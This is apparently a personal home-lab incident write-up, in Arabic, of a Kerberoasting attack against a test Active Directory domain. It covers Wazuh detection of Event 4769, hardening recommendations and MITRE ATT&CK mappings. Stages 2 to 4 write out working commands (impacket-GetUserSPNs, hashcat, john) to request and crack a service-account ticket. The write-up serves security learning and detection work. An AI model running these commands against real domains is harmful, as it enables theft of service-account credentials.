# INC-004: Kerberoasting - Full Attack Chain

**الحالة:** مغلق - تم الكشف والكسر
**الخطورة:** حرجة
**التاريخ:** 8 ديسمبر 2026
**المهاجم:** Kali - 192.168.56.104
**الضحية:** DC - 192.168.56.105 - WIN-6903S1RPP06 - N2local.com

## الملخص
تم طلب تذكرة خدمة Kerberos لحساب خدمة، وسحب الهاش، وكسره، والوصول لباسورد حساب الخدمة. تم الكشف في Wazuh بـ 24 حدث 4769.

## المرحلة 1: إنشاء حسابات دومين حقيقية
- Get-ADDomain - DNSRoot: N2local.com - تأكد انه DC حقيقي
- New-ADUser testuser2 - Password123! - Enabled
- New-ADUser svc_sql2 - Password123! - Enabled
- Set-ADUser svc_sql2 -ServicePrincipalNames MSSQLSvc/WIN-6903S1RPP06.N2local.com:1433
- الدرس: net user يخلق Local User، New-ADUser يخلق Domain User

## المرحلة 2: طلب التذكرة
- الأمر: impacket-GetUserSPNs -request -dc-ip 192.168.56.105 N2local.com/testuser2:'Password123!'
- النتيجة: MSSQLSvc/WIN-6903S1RPP06.N2local.com:1433 svc_sql2
- الهاش: $krb5tgs$23$*svc_sql2$N2LOCAL.COM$...

## المرحلة 3: حفظ الهاش
- impacket-GetUserSPNs -request -dc-ip 192.168.56.105 -outputfile hash.txt ...
- cat hash.txt - نفس الهاش

## المرحلة 4: كسر الهاش
- echo Password123! > pass.txt
- hashcat -m 13100 hash.txt pass.txt --force - فشل - Not enough device memory - VM ما فيه GPU
- john --format=krb5tgs hash.txt --wordlist=pass.txt - نجح
- النتيجة: Password123! (svc_sql2) - 1g DONE - Cracked

## الكشف في Wazuh
- البحث عن 4769: 24 ضربة
- الحقول: targetUserName, targetDomainName N2LOCAL.COM, service WIN-6903S1RPP06$, ticketOptions 0x40810000
- الدرس: البحث بـ eventID لحاله ما يشتغل دايما، البحث باسم الخدمة يشتغل

## التوصيات
1. باسوردات حسابات الخدمة لازم تكون طويلة عشوائية 25+ حرف، مو Password123!
2. تفعيل AES فقط، تعطيل RC4 - RC4 ضعيف وينكسر بسرعة
3. مراقبة 4769: يوزر واحد يطلب تذاكر كثيرة في دقيقة = Kerberoasting
4. استخدام Group Managed Service Accounts gMSA - باسوردها يتغير تلقائيا كل 30 يوم
5. عدم استخدام حساب خدمة واحد لأكثر من خدمة

## MITRE ATT&CK
- T1558.003 - Kerberoasting
- T1558 - Steal or Forge Kerberos Tickets
- T1552 - Unsecured Credentials
- T1078 - Valid Accounts
